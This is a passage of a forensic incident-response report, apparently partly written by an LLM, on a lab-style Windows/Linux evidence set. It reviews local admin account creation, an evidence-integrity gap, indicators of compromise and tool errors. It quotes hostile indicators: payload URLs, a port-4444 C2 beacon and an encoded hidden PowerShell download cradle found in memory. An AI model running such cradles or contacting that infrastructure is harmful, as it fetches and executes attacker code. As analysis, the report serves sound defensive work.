- offset 444299: `http://185.220.101.1/payload.ps1` (ioc:617)
- offset 400436: `beacon callback 185.220.101.1:4444?` (ioc:612 occurrence)

Why it matters: this describes a full two-stage delivery chain — a domain-hosted binary (`stage2.bin`) and an IP-hosted PowerShell payload (`payload.ps1`) — plus a C2 beacon endpoint on TCP/4444 that matches the port used by the reverse shell in /tmp/drop.sh (disk:24). The `.ps1` payload is consistent with the encoded PowerShell download cradle seen in memory (strhit:1) and in the Startup script (disk:10), and the staging hostnames are not referenced anywhere on the disk image, meaning the disk alone under-reports the infrastructure.

Caveats / confidence: the memory image is only 512 KB and is not a parseable kernel memory image (Volatility pslist/cmdline/netscan/malfind all failed — tool:7 to tool:11), so these are unvalidated strings with no owning process, no socket, and no proof the URLs were fetched. `cdn.evil-update.xyz` and the "beacon callback" phrasing look like constructed/lab content and the URLs resolve to no observed traffic in this evidence set. Treated as high-severity because of the specificity and the port match to the confirmed reverse shell, with medium confidence.

**Recommendation:** Block cdn.evil-update.xyz and 185.220.101.1 in DNS and egress filtering; search DNS/proxy/firewall logs for resolutions of cdn.evil-update.xyz and retrieval of stage2.bin or payload.ps1 to identify all affected hosts and the first contact time; pull the stage2 binary for analysis if it was cached anywhere.

**Evidence refs:** `ioc:615`, `ioc:616`, `ioc:617`, `ioc:612`, `strhit:1`, `disk:24`, `disk:10`

| Ref | Resolved evidence |
|---|---|
| `ioc:615` | IOC domain=cdn.evil-update.xyz (occurrences: 1) |
| `ioc:616` | IOC url=http://cdn.evil-update.xyz/stage2.bin (occurrences: 1) |
| `ioc:617` | IOC url=http://185.220.101.1/payload.ps1 (occurrences: 1) |
| `ioc:612` | IOC ipv4=185.220.101.1 (occurrences: 3) |
| `strhit:1` | Memory string (encoded_powershell @ offset 70445): powershell.exe -NoP -W hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA |
| `disk:24` | Disk file [suspicious_script] /tmp/drop.sh (56 bytes) |
| `disk:10` | Disk file [persistence] /Users/alice/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/updater.vbs (79 bytes) |

### [F-2] User account 'fsir' created
**Severity:** MEDIUM · **Confidence:** medium · **Status:** open · **Category:** persistence · **Source:** rule · **ATT&CK:** T1136.001 (Local Account), T1098 (Account Manipulation)

Evidence verified but malicious intent NOT established — severity downgraded high→medium.

Fact: evtx:51 — 4720, 2016-07-08T18:15:23.398026Z, computer WIN-03DLIIOFRRA: local account `fsir` created (RID 1000, SID S-1-5-21-2603537626-3982775912-406486804-1000, PrimaryGroupId 513), actor SubjectUserName = `WIN-03DLIIOFRRA$` / SubjectSid S-1-5-18 (i.e. SYSTEM / machine account context, WORKGROUP host, not a domain admin).

Context established during this review (benign alternative):
- The log shows the host being built: built-in group creation (evtx:4, 6, 8, 10, 12, 14, 4731) at 18:12:51 and a rename from `37L4247F27-25` (last record evtx:38, 18:14:59) to `WIN-03DLIIOFRRA` (first record evtx:43, 18:15:19, 4608 Windows starting up) minutes before `fsir` was created.
- `fsir` was created, enabled, given a password and added to Users + Administrators within 31 ms (evtx:51, 52, 54, 57, 58) — the signature of a single scripted/`net user`-style provisioning action, not of interactive attacker hands-on-keyboard.
- The host is a standalone WORKGROUP VMware VM (VMware Tools time-sync events evtx:143, 259, 292; 620 audit-settings-changes 4907 e.g. evtx:210; 36 event-log service stop/start cycles 1100 e.g. evtx:38) — pattern consistent with an admin/audit-policy test lab.
- No external logon exists anywhere in the log: all 583 event 4624 records originate from 127.0.0.1 / ::1 / "-" (type 5 service, type 2/7 console, type 3 ANONYMOUS LOGON).

Still needs verification: `fsir` obtained local Administrator rights (F-8) and later created a second admin account `archir` (F-10); this must be confirmed against change-management records. If no authorisation exists, treat as unauthorised local admin persistence (T1136.001).

**Recommendation:** Correlate with change-management records and the actor account; verify group membership and disable unauthorized accounts.

**Evidence refs:** `evtx:51`, `evtx:43`, `evtx:38`, `evtx:14`

| Ref | Resolved evidence |
|---|---|
| `evtx:51` | 2016-07-08T18:15:23.398026Z [Security] User account created: fsir by=WIN-03DLIIOFRRA$ |
| `evtx:43` | 2016-07-08T18:15:19.482418Z [Security] Windows starting up (event 4608): _system={'Provider': 'Microsoft-Windows-Security-Auditing', 'EventID': '4608', 'Version': '0', 'L… |
| `evtx:38` | 2016-07-08T18:14:59.617464Z [Security] Event logging service shut down (event 1100): _system={'Provider': 'Microsoft-Windows-Eventlog', 'EventID': '1100', 'Version': '0', 'Level': '4… |
| `evtx:14` | 2016-07-08T18:12:51.790840Z [Security] Event 4731: _system={'Provider': 'Microsoft-Windows-Security-Auditing', 'EventID': '4731', 'Version': '0', 'L… TargetUserName=Cryptographic Operators TargetDomainName=Builtin TargetSid=S-1-5-32-569 SubjectUserSid=S-1-5-… |

### [F-3] User account 'fsir' enabled
**Severity:** MEDIUM · **Confidence:** medium · **Status:** open · **Category:** persistence · **Source:** rule · **ATT&CK:** T1136.001 (Local Account), T1098 (Account Manipulation)

Evidence verified, malicious intent NOT established — downgraded high→medium. evtx:52 (4722, 2016-07-08T18:15:23.398026Z, WIN-03DLIIOFRRA): `fsir` enabled by actor `WIN-03DLIIOFRRA$` (SYSTEM context). Same timestamp as the 4720 creation (evtx:51) — part of the standard account-creation sequence (4720+4722+4724+4732 in the same millisecond window), on a freshly built WORKGROUP lab VM (see F-2 for build context and the 37L4247F27-25→WIN-03DLIIOFRRA rename at evtx:43). No external logon or adversary tooling in the EVTX corroborates malicious use.

**Recommendation:** Correlate with change-management records and the actor account; verify group membership and disable unauthorized accounts.

**Evidence refs:** `evtx:52`, `evtx:51`, `evtx:43`

| Ref | Resolved evidence |
|---|---|
| `evtx:52` | 2016-07-08T18:15:23.398026Z [Security] User account enabled: target=fsir by=WIN-03DLIIOFRRA$ |
| `evtx:51` | 2016-07-08T18:15:23.398026Z [Security] User account created: fsir by=WIN-03DLIIOFRRA$ |
| `evtx:43` | 2016-07-08T18:15:19.482418Z [Security] Windows starting up (event 4608): _system={'Provider': 'Microsoft-Windows-Security-Auditing', 'EventID': '4608', 'Version': '0', 'L… |

### [F-4] Account 'fsir' added to group 'S-1-5-21-2603537626-3982775912-406486804-513'
**Severity:** MEDIUM · **Confidence:** medium · **Status:** open · **Category:** persistence · **Source:** rule · **ATT&CK:** T1098 (Account Manipulation), T1078.002 (Domain Accounts)

Evidence verified, malicious intent NOT established — downgraded high→medium. evtx:50 (4728, 2016-07-08T18:15:23.398026Z): member S-1-5-21-...-1000 (= `fsir`) added to global group S-1-5-21-...-513 (Domain Users on this standalone host) by `WIN-03DLIIOFRRA$`. Note the event's TargetUserName field is literally "None"; the group name was resolved by the parser from the group SID. This is a normal consequence of creating the account with PrimaryGroupId 513 (evtx:51), not an independent persistence step. See F-2 for full build context.

**Recommendation:** Correlate with change-management records and the actor account; verify group membership and disable unauthorized accounts.

**Evidence refs:** `evtx:50`, `evtx:51`

| Ref | Resolved evidence |
|---|---|
| `evtx:50` | 2016-07-08T18:15:23.398026Z [Security] Member added to global group: member=S-1-5-21-2603537626-3982775912-406486804-1000 group=S-1-5-21-2603537626-3982775912-406486804-513 by=WIN-03DLIIOFRRA$ |
| `evtx:51` | 2016-07-08T18:15:23.398026Z [Security] User account created: fsir by=WIN-03DLIIOFRRA$ |

### [F-6] Account 'fsir' added to group 'Users'
**Severity:** MEDIUM · **Confidence:** medium · **Status:** open · **Category:** persistence · **Source:** rule · **ATT&CK:** T1098 (Account Manipulation), T1078.002 (Domain Accounts)

Evidence verified, malicious intent NOT established — downgraded high→medium. evtx:54 (4732, 2016-07-08T18:15:23.413626Z): `fsir` (S-1-5-21-...-1000) added to local group `Users` by `WIN-03DLIIOFRRA$`. Automatic part of the account-provisioning sequence that occurred seconds after the lab VM was renamed and initialised (see F-2, evtx:43). No corroborating malicious activity in the EVTX.

**Recommendation:** Correlate with change-management records and the actor account; verify group membership and disable unauthorized accounts.

**Evidence refs:** `evtx:54`, `evtx:43`

| Ref | Resolved evidence |
|---|---|
| `evtx:54` | 2016-07-08T18:15:23.413626Z [Security] Member added to local group: member=S-1-5-21-2603537626-3982775912-406486804-1000 group=Users by=WIN-03DLIIOFRRA$ |
| `evtx:43` | 2016-07-08T18:15:19.482418Z [Security] Windows starting up (event 4608): _system={'Provider': 'Microsoft-Windows-Security-Auditing', 'EventID': '4608', 'Version': '0', 'L… |

### [F-8] Account 'fsir' added to group 'Administrators'
**Severity:** MEDIUM · **Confidence:** medium · **Status:** open · **Category:** persistence · **Source:** rule · **ATT&CK:** T1098 (Account Manipulation), T1078.002 (Domain Accounts)

Evidence verified; malicious intent NOT established — downgraded high→medium, but this is the highest-value item in the account cluster and requires change validation.

- evtx:58 — 2016-07-08T18:15:23.429226Z: `fsir` (S-1-5-21-...-1000) added to local group `Administrators` by `WIN-03DLIIOFRRA$`.
- evtx:821 — 2016-07-16T00:18:31.395491Z: same member re-added to `Administrators`, this time by `archir`.
- evtx:760 — 2016-07-09T22:29:34.548521Z: 4733 shows the same member (RID 1000) REMOVED from `Administrators` by itself (SubjectSid ...-1000) — evidence of deliberate administrator lifecycle management rather than stealthy persistence.

Interpretation: a newly created local account was granted local Administrator rights on a standalone WORKGROUP VMware lab host during initial build, later removed and re-added. This is plausible legitimate lab administration, but it is also the exact behaviour of unauthorised local admin persistence, and `fsir` subsequently created a second admin account (`archir`, F-10). Confirm against change-management / lab-ownership records.
Cross-check: neither `fsir` nor `archir` appears anywhere in the disk image, registry hives or memory evidence (lookup_entity "fsir" → 0 disk/registry/memory hits), so there is no evidence these accounts were used in the malicious activity seen in F-17 to F-26.

**Recommendation:** Correlate with change-management records and the actor account; verify group membership and disable unauthorized accounts.

**Evidence refs:** `evtx:58`, `evtx:821`, `evtx:760`

| Ref | Resolved evidence |
|---|---|
| `evtx:58` | 2016-07-08T18:15:23.429226Z [Security] Member added to local group: member=S-1-5-21-2603537626-3982775912-406486804-1000 group=Administrators by=WIN-03DLIIOFRRA$ |
| `evtx:821` | 2016-07-16T00:18:31.395491Z [Security] Member added to local group: member=S-1-5-21-2603537626-3982775912-406486804-1000 group=Administrators by=archir |
| `evtx:760` | 2016-07-09T22:29:34.548521Z [Security] Event 4733: _system={'Provider': 'Microsoft-Windows-Security-Auditing', 'EventID': '4733', 'Version': '0', 'L… MemberSid=S-1-5-21-2603537626-3982775912-406486804-1000 TargetUserName=Administrators TargetDomainName=Built… |

### [F-10] User account 'archir' created
**Severity:** MEDIUM · **Confidence:** medium · **Status:** open · **Category:** persistence · **Source:** rule · **ATT&CK:** T1136.001 (Local Account), T1098 (Account Manipulation)

Evidence verified, malicious intent NOT established — downgraded high→medium. evtx:182 (4720, 2016-07-08T22:23:19.291937Z, WIN-03DLIIOFRRA): local account `archir` created (RID 1001, S-1-5-21-...-1001) by actor `fsir` — i.e. by the account created ~4 hours earlier (evtx:51), not by SYSTEM.

This is the more notable of the two account creations because a non-SYSTEM user provisioned a second account, which `fsir` then added to Administrators (F-15, evtx:752). On the other hand, at 22:16:31 the guest clock was advanced by exactly 4 hours by VMware Tools (evtx:143, 4616: PreviousTime 18:16:31 → NewTime 22:16:31), so the 4-hour gap is a clock artefact, not evidence of elapsed human activity.

Also of note: `fsir` and `archir` are the only two locally created accounts; both exist only in the EVTX, and neither appears in the disk/memory artifacts of this case.

**Recommendation:** Correlate with change-management records and the actor account; verify group membership and disable unauthorized accounts.

**Evidence refs:** `evtx:182`, `evtx:143`

| Ref | Resolved evidence |
|---|---|
| `evtx:182` | 2016-07-08T22:23:19.291937Z [Security] User account created: archir by=fsir |
| `evtx:143` | 2016-07-08T22:16:31.244999Z [Security] Event 4616: _system={'Provider': 'Microsoft-Windows-Security-Auditing', 'EventID': '4616', 'Version': '1', 'L… SubjectUserSid=S-1-5-18 SubjectUserName=WIN-03DLIIOFRRA$ SubjectDomainName=WORKGROUP SubjectLogonId=0x000000… |

### [F-11] User account 'archir' enabled
**Severity:** MEDIUM · **Confidence:** medium · **Status:** open · **Category:** persistence · **Source:** rule · **ATT&CK:** T1136.001 (Local Account), T1098 (Account Manipulation)

Evidence verified, malicious intent NOT established — downgraded high→medium. evtx:183 (4722, 2016-07-08T22:23:19.291937Z): `archir` enabled by `fsir`, same millisecond as the 4720 creation (evtx:182) and the group additions (evtx:181, 185). Standard scripted account-creation sequence; see F-10 for context (VMware Tools clock jump at evtx:143 explains the 4-hour apparent gap from the fsir creation).

**Recommendation:** Correlate with change-management records and the actor account; verify group membership and disable unauthorized accounts.

**Evidence refs:** `evtx:183`, `evtx:182`, `evtx:143`

| Ref | Resolved evidence |
|---|---|
| `evtx:183` | 2016-07-08T22:23:19.291937Z [Security] User account enabled: target=archir by=fsir |
| `evtx:182` | 2016-07-08T22:23:19.291937Z [Security] User account created: archir by=fsir |
| `evtx:143` | 2016-07-08T22:16:31.244999Z [Security] Event 4616: _system={'Provider': 'Microsoft-Windows-Security-Auditing', 'EventID': '4616', 'Version': '1', 'L… SubjectUserSid=S-1-5-18 SubjectUserName=WIN-03DLIIOFRRA$ SubjectDomainName=WORKGROUP SubjectLogonId=0x000000… |

### [F-12] Account 'archir' added to group 'S-1-5-21-2603537626-3982775912-406486804-513'
**Severity:** MEDIUM · **Confidence:** medium · **Status:** open · **Category:** persistence · **Source:** rule · **ATT&CK:** T1098 (Account Manipulation), T1078.002 (Domain Accounts)

Evidence verified, malicious intent NOT established — downgraded high→medium. evtx:181 (4728, 2016-07-08T22:23:19.291937Z): `archir` (S-1-5-21-...-1001) added to global group S-1-5-21-...-513 by `fsir`. As with F-4, the event TargetUserName is "None" and the group name comes from SID resolution; this is the automatic consequence of creating the account with PrimaryGroupId 513, not a separate persistence action.

**Recommendation:** Correlate with change-management records and the actor account; verify group membership and disable unauthorized accounts.

**Evidence refs:** `evtx:181`, `evtx:182`

| Ref | Resolved evidence |
|---|---|
| `evtx:181` | 2016-07-08T22:23:19.291937Z [Security] Member added to global group: member=S-1-5-21-2603537626-3982775912-406486804-1001 group=S-1-5-21-2603537626-3982775912-406486804-513 by=fsir |
| `evtx:182` | 2016-07-08T22:23:19.291937Z [Security] User account created: archir by=fsir |

### [F-14] Account 'archir' added to group 'Users'
**Severity:** MEDIUM · **Confidence:** medium · **Status:** open · **Category:** persistence · **Source:** rule · **ATT&CK:** T1098 (Account Manipulation), T1078.002 (Domain Accounts)

Evidence verified, malicious intent NOT established — downgraded high→medium. evtx:185 (4732, 2016-07-08T22:23:19.307537Z): `archir` (S-1-5-21-...-1001) added to local group `Users` by `fsir`, part of the same millisecond-scale creation sequence as evtx:182/181/183. No malicious corroboration in the log.

**Recommendation:** Correlate with change-management records and the actor account; verify group membership and disable unauthorized accounts.

**Evidence refs:** `evtx:185`, `evtx:182`

| Ref | Resolved evidence |
|---|---|
| `evtx:185` | 2016-07-08T22:23:19.307537Z [Security] Member added to local group: member=S-1-5-21-2603537626-3982775912-406486804-1001 group=Users by=fsir |
| `evtx:182` | 2016-07-08T22:23:19.291937Z [Security] User account created: archir by=fsir |

### [F-15] Account 'archir' added to group 'Administrators'
**Severity:** MEDIUM · **Confidence:** medium · **Status:** open · **Category:** persistence · **Source:** rule · **ATT&CK:** T1098 (Account Manipulation), T1078.002 (Domain Accounts)

Evidence verified; malicious intent NOT established — downgraded high→medium. evtx:752 (4732, 2016-07-09T22:25:47.620905Z): `archir` (S-1-5-21-...-1001) added to local group `Administrators` by `fsir`.

Timeline note: this is the only event that gives `archir` admin rights, and it occurred 4 minutes before `fsir` removed ITSELF from Administrators (evtx:760, 2016-07-09T22:29:34Z) — i.e. an admin-rights handover between the two accounts. That pattern fits either an administrator rotating/transferring access on a lab VM or an attacker replacing one backdoor admin account with another. Requires change-management / ownership validation on host WIN-03DLIIOFRRA.
No corroboration in other artifacts: `archir` appears only in this EVTX (0 disk, 0 registry, 0 memory hits).

**Recommendation:** Correlate with change-management records and the actor account; verify group membership and disable unauthorized accounts.

**Evidence refs:** `evtx:752`, `evtx:760`

| Ref | Resolved evidence |
|---|---|
| `evtx:752` | 2016-07-09T22:25:47.620905Z [Security] Member added to local group: member=S-1-5-21-2603537626-3982775912-406486804-1001 group=Administrators by=fsir |
| `evtx:760` | 2016-07-09T22:29:34.548521Z [Security] Event 4733: _system={'Provider': 'Microsoft-Windows-Security-Auditing', 'EventID': '4733', 'Version': '0', 'L… MemberSid=S-1-5-21-2603537626-3982775912-406486804-1000 TargetUserName=Administrators TargetDomainName=Built… |

### [F-16] Account 'fsir' added to group 'Performance Log Users'
**Severity:** MEDIUM · **Confidence:** medium · **Status:** open · **Category:** persistence · **Source:** rule · **ATT&CK:** T1098 (Account Manipulation), T1078.002 (Domain Accounts)

Evidence verified, malicious intent NOT established — downgraded high→medium. evtx:917 (4732, 2016-07-16T00:37:38.473022Z): `fsir` (S-1-5-21-...-1000) added to the built-in local group `Performance Log Users` by `WIN-03DLIIOFRRA$` (SYSTEM context), 19 minutes after `archir` re-added `fsir` to Administrators (evtx:821, 2016-07-16T00:18:31Z).

Analyst note: `Performance Log Users` membership can be abused for ETW/session-data collection (a known privilege-escalation / credential-access adjacent technique), so this is worth confirming. However the same log window contains 102 × 5058/5061 cryptographic key operations (e.g. evtx:918, 5056 by ncrypt.dll at 2016-07-16T00:44:05Z) indicating active security-audit/crypto testing on this VM, which is the more likely explanation. Validate with the host owner.

**Recommendation:** Correlate with change-management records and the actor account; verify group membership and disable unauthorized accounts.

**Evidence refs:** `evtx:917`, `evtx:821`, `evtx:918`

| Ref | Resolved evidence |
|---|---|
| `evtx:917` | 2016-07-16T00:37:38.473022Z [Security] Member added to local group: member=S-1-5-21-2603537626-3982775912-406486804-1000 group=Performance Log Users by=WIN-03DLIIOFRRA$ |
| `evtx:821` | 2016-07-16T00:18:31.395491Z [Security] Member added to local group: member=S-1-5-21-2603537626-3982775912-406486804-1000 group=Administrators by=archir |
| `evtx:918` | 2016-07-16T00:44:05.543161Z [Security] Event 5056: _system={'Provider': 'Microsoft-Windows-Security-Auditing', 'EventID': '5056', 'Version': '0', 'L… SubjectUserSid=S-1-5-18 SubjectUserName=WIN-03DLIIOFRRA$ SubjectDomainName=WORKGROUP SubjectLogonId=0x000000… |

### [F-28] Evidence integrity gap: disk filesystem is a mixed-OS synthetic image with non-usable timestamps and no linkage to the Windows Security log
**Severity:** LOW · **Confidence:** high · **Status:** open · **Category:** correlation · **Source:** agent · **ATT&CK:** —

Cross-artifact review found that the disk evidence cannot be used to build a timeline and does not tie the malicious files to the Windows host in the event log.

Observed facts:
1. Single partition, Ext4 (evidence:2#0; mmls returned no partition table — tool:2), yet the tree contains Linux paths (/home/alice/.ssh, /etc/cron.d, /tmp, /var/www/html, /root) AND Windows paths (/Users/alice/AppData/..., /Windows/System32/config/SYSTEM, /Windows/System32/winevt/Logs/Security.evtx) — disk:10 to disk:35. A Linux filesystem holding Windows registry hives and a Windows event log is not a native Windows volume.
2. Every one of the 35 recovered files/directories carries the IDENTICAL modification time 2026-12-28T17:22:15Z (disk:10, 16, 20, 24, 28, 32, 35 ...). This timestamp is ~10 years after the EVTX window (2016-07 to 2017-04) and is clearly an image-construction/acquisition artefact, so file mtime cannot be used to date any of the persistence artifacts (web shell, cron, authorized_keys, drop.sh, updater.vbs).
3. `/Windows/System32/winevt/Logs/Security.evtx` on the image (disk:35) is byte-identical to standalone evidence:1 (flag `duplicate_evtx_of_evidence:1`; extraction skipped — tool:4), so evidence:1 and the Windows portion of the image come from the same source host.
4. However that Security log contains NO activity for the user `alice` whose profile/hives are on the image (lookup_entity "alice" → 0 EVTX records; the only non-system accounts in the log are `fsir` and `archir`), and the registry hives contain no adversary persistence: the only Run key is the legitimate Windows Sidebar entry (reg:1), all 417 service ImagePaths are under \SystemRoot\system32\ (no user-writable paths), and LSA/Session Manager values are default (reg:64-67).
5. No EVTX record references the malicious infrastructure (lookup_entity "185.220.101.1" → 0 events), no external logon exists (all 583 4624 events are from 127.0.0.1/::1/"-"), and no process-creation (4688), Sysmon, PowerShell (4104) or Defender telemetry is present in the evidence set.

Interpretation: the malicious disk/memory artifacts (alice profile, Linux persistence, web shell, memory strings) and the Windows Security log (WIN-03DLIIOFRRA, fsir/archir) are two disjoint activity sets with no shared user, host, path or network indicator. Attributing the account-management events to the same actor as the implants is therefore unsubstantiated. The image packaging also means the disk artifacts should be treated as content evidence only, not as temporal evidence.

Caveat: the ext4 image could in principle be a forensic collection of a container/VM overlay in which Windows files were staged by an operator; that hypothesis cannot be tested with the artifacts available (no MFT/USN journal, no filesystem timestamps other than the uniform mtime, no shell history).

**Recommendation:** Re-acquire the affected hosts natively (Windows volume with $MFT/$UsnJrnl and file timestamps; Linux host with /var/log, shell history, systemd journal, psacct) and obtain the correct acquisition timestamps, because the current image cannot support a defensible timeline. Request change-management records for host WIN-03DLIIOFRRA and for the creation of accounts fsir and archir to close the account-management question.

**Evidence refs:** `disk:35`, `disk:32`, `disk:10`, `disk:16`, `disk:20`, `disk:24`, `disk:28`, `reg:1`, `reg:64`, `tool:2`, `tool:4`, `evidence:2`, `evidence:3`

| Ref | Resolved evidence |
|---|---|
| `disk:35` | Disk file [evtx] /Windows/System32/winevt/Logs/Security.evtx (2166784 bytes) |
| `disk:32` | Disk file [registry_hive] /Windows/System32/config/SYSTEM (11771904 bytes) |
| `disk:10` | Disk file [persistence] /Users/alice/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup/updater.vbs (79 bytes) |
| `disk:16` | Disk file [persistence] /home/alice/.ssh/authorized_keys (62 bytes) |
| `disk:20` | Disk file [persistence] /etc/cron.d/backup (66 bytes) |
| `disk:24` | Disk file [suspicious_script] /tmp/drop.sh (56 bytes) |
| `disk:28` | Disk file [webshell] /var/www/html/shell.php (30 bytes) |
| `reg:1` | Registry [run_key] Software\Microsoft\Windows\CurrentVersion\Run :: Sidebar = %ProgramFiles%\Windows Sidebar\Sidebar.exe /autoRun |

### Dismissed findings (audit trail)

- **F-1** User account 'Administrator' changed — False positive for malicious activity — provisioning byproduct. evtx:33 (4738, 2016-07-08T18:14:43Z) is by computer account 37L4247F27-25$ and evtx:121/122 (18:15:50Z) by WIN-03DLIIOFRRA$ (SYSTEM context). These fall inside the OS build/rename window (last 37L4247F27-25 record evtx:38 at 18:14:59, first WIN-03DLIIOFRRA record evtx:43 at 18:15:19) on a standalone WORKGROUP VMware VM, alongside built-in group creation (evtx:4-14) and bulk 4781 group-rename events (evtx:80-119). Attribute change on the built-in Administrator account during image initialisation is expected administrative behaviour; no follow-on misuse of Administrator is present anywhere in the 2261-record log (no type-2/3 Administrator logons from any non-local address).
- **F-5** User account 'fsir' changed — Duplicate / byproduct of the account-creation sequence already covered by F-2. evtx:53 and evtx:56 (4738, both 2016-07-08T18:15:23Z) are the flag/value updates that Windows emits as part of the same create-enable-set-password-group sequence (evtx:51 4720 → 52 4722 → 53/56 4738 → 57 4724 → 58 4732) generated by a single scripted provisioning action, not separate adversarial actions. Retained analytically under F-2 and F-8.
- **F-7** User account 'fsir' password reset — Duplicate / byproduct of the account-creation sequence covered by F-2. evtx:57 (4724, 2016-07-08T18:15:23.429226Z, actor WIN-03DLIIOFRRA$ = SYSTEM) is the password assignment step of the 4720/4722/4724 sequence issued 31 ms after the account was created — standard behaviour of `net user /add`-style provisioning on a freshly built lab VM. Documented within F-2; no evidence of an adversary setting a password on an existing account.
- **F-9** User account 'Guest' changed — False positive — provisioning byproduct. evtx:123/124 (4738, 2016-07-08T18:15:50Z, target `Guest`, actor WIN-03DLIIOFRRA$ = SYSTEM context) occur in the same second as the bulk built-in-group rename events (evtx:80-119) and the Administrator attribute changes (evtx:121/122), i.e. during initial VM image configuration. No Guest logon exists in the entire log (the only type-3 logons are ANONYMOUS LOGON from "-"), so there is no evidence of Guest-account abuse.
- **F-13** User account 'archir' changed — Duplicate / byproduct of the account-creation sequence covered by F-10. evtx:184, 186, 187 (4738, 2016-07-08T22:23:19Z, target `archir`, actor `fsir`) are attribute updates emitted within 63 ms of the 4720 creation (evtx:182) and group additions (evtx:181, 185). Part of a single scripted account-creation action; retained analytically under F-10 and F-15.

# Appendix B — Indicators of Compromise
Top 5 of 5 public indicators (full list in `iocs.json`):

| Ref | Type | Value | Occurrences | First seen (UTC) | Last seen (UTC) | Sources |
|---|---|---|---|---|---|---|
| ioc:612 | ipv4 | `185.220.101.1` | 3 | 2026-12-28T17:22:15.000000Z | 2026-12-28T17:47:37Z | disk:persistence, disk:suspicious_script, memory:strings:ascii |
| ioc:614 | url | `http://185.220.101.1/update.sh` | 1 | 2026-12-28T17:22:15.000000Z | 2026-12-28T17:22:15.000000Z | disk:persistence |
| ioc:615 | domain | `cdn.evil-update.xyz` | 1 | 2026-12-28T17:47:37Z | 2026-12-28T17:47:37Z | memory:strings:ascii |
| ioc:616 | url | `http://cdn.evil-update.xyz/stage2.bin` | 1 | 2026-12-28T17:47:37Z | 2026-12-28T17:47:37Z | memory:strings:ascii |
| ioc:617 | url | `http://185.220.101.1/payload.ps1` | 1 | 2026-12-28T17:47:37Z | 2026-12-28T17:47:37Z | memory:strings:ascii |

Private/local IPs, common vendor domains and raw file paths are retained in the database but excluded from this table to reduce noise.

# Appendix C — Evidence, Coverage & Parser Diagnostics
| ID | File | Kind / Subtype | Size | SHA-256 | Status | Notes |
|---|---|---|---|---|---|---|
| 1 | security.evtx | evtx / — | 2.1 MB | `5f29a03cf8c1b4bfbd82c4074ccc81ecfe85d7ee15375afc352ed5025c9a4d8d` | completed | — |
| 2 | demo_win.dd | disk / raw | 90.0 MB | `06084e8277b7ba8d2bbaa35ad629f846990e7c61ab615626f49fd1f091dcc2e7` | completed | — |
| 3 | demo.mem | memory / raw | 512.0 KB | `9d056111b83540651facf31ad80d6836820f308afc7815825c3d3797d89d041a` | completed_with_warnings | windows.info.Info: error; windows.pslist.PsList: error; windows.cmdline.CmdLine: error; windows.netscan.NetScan: error; windows.malfind.Mal… |

Non-OK parser/tool runs:

| Ref | Evidence | Tool / plugin | Status | Detail |
|---|---|---|---|---|
| tool:2 | 2 | mmls / — | warning | mmls returned no partition table |
| tool:4 | 2 | evtx_parser / disk-extracted | skipped | /Windows/System32/winevt/Logs/Security.evtx skipped: byte-identical EVTX already parsed as duplicate_evtx_of_evidence:1 |
| tool:7 | 3 | volatility3 / windows.info.Info | error | Unable to validate the plugin requirements: ['plugins.Info.kernel.layer_name', 'plugins.Info.kernel.symbol_table_name'] |
| tool:8 | 3 | volatility3 / windows.pslist.PsList | error | Unable to validate the plugin requirements: ['plugins.PsList.kernel.layer_name', 'plugins.PsList.kernel.symbol_table_name'] |
| tool:9 | 3 | volatility3 / windows.cmdline.CmdLine | error | Unable to validate the plugin requirements: ['plugins.CmdLine.kernel.layer_name', 'plugins.CmdLine.kernel.symbol_table_name'] |
| tool:10 | 3 | volatility3 / windows.netscan.NetScan | error | Unable to validate the plugin requirements: ['plugins.NetScan.kernel.layer_name', 'plugins.NetScan.kernel.symbol_table_name'] |
| tool:11 | 3 | volatility3 / windows.malfind.Malfind | error | Unable to validate the plugin requirements: ['plugins.Malfind.kernel.layer_name', 'plugins.Malfind.kernel.symbol_table_name'] |
| tool:13 | 3 | volatility3 / linux.pslist.PsList | error | Unable to validate the plugin requirements: ['plugins.PsList.kernel.layer_name', 'plugins.PsList.kernel.symbol_table_name'] |

Tool runs recorded: 13 (see `case_manifest.json` / database `tool_runs` for full audit trail).

# Appendix D — Methodology & Limitations
- Evidence #3 (demo.mem) status **completed_with_warnings**: windows.info.Info: error; windows.pslist.PsList: error; windows.cmdline.CmdLine: error; windows.netscan.NetScan: error; windows.malfind.Malfind: error
- Parser/tool issue: `volatility3/linux.pslist.PsList` → **error** Unable to validate the plugin requirements: ['plugins.PsList.kernel.layer_name', 'plugins.PsList.kernel.symbol_table_name']
- Parser/tool issue: `volatility3/windows.malfind.Malfind` → **error** Unable to validate the plugin requirements: ['plugins.Malfind.kernel.layer_name', 'plugins.Malfind.kernel.symbol_table_name']
- Parser/tool issue: `volatility3/windows.netscan.NetScan` → **error** Unable to validate the plugin requirements: ['plugins.NetScan.kernel.layer_name', 'plugins.NetScan.kernel.symbol_table_name']
- Parser/tool issue: `volatility3/windows.cmdline.CmdLine` → **error** Unable to validate the plugin requirements: ['plugins.CmdLine.kernel.layer_name', 'plugins.CmdLine.kernel.symbol_table_name']
- Parser/tool issue: `volatility3/windows.pslist.PsList` → **error** Unable to validate the plugin requirements: ['plugins.PsList.kernel.layer_name', 'plugins.PsList.kernel.symbol_table_name']
- Parser/tool issue: `volatility3/windows.info.Info` → **error** Unable to validate the plugin requirements: ['plugins.Info.kernel.layer_name', 'plugins.Info.kernel.symbol_table_name']
- Parser/tool issue: `evtx_parser/disk-extracted` → **skipped** 
- Network/host telemetry outside the provided images (proxy, DNS, firewall, EDR, domain controller logs) was not available; conclusions are limited to the acquired evidence.
- Deterministic heuristics (encoded PowerShell, LOLBins, malfind, service paths, etc.) can produce false positives; severity/confidence reflect this uncertainty and should be validated by an analyst.
- Memory parsing depends on Volatility 3 symbol availability; without matching symbols, process/network/injection coverage is reduced to string-based indicators.
- Disk parsing extracts only targeted high-value files (registry hives, EVTX, web/persistence/script artifacts) within configured size budgets; unextracted files remain listed in the database metadata.
- Analysis configuration: Volatility profile `quick`, max disk files `250000`, extraction budget `512.0 MB`.
- AI analysis: the narrative was produced by an LLM (DeepSeek V4.1 Flash) from tool outputs. Treat its narrative as analyst work product that must be reviewed; validated findings, IOCs and evidence tables in the appendices are generated deterministically from the case database.

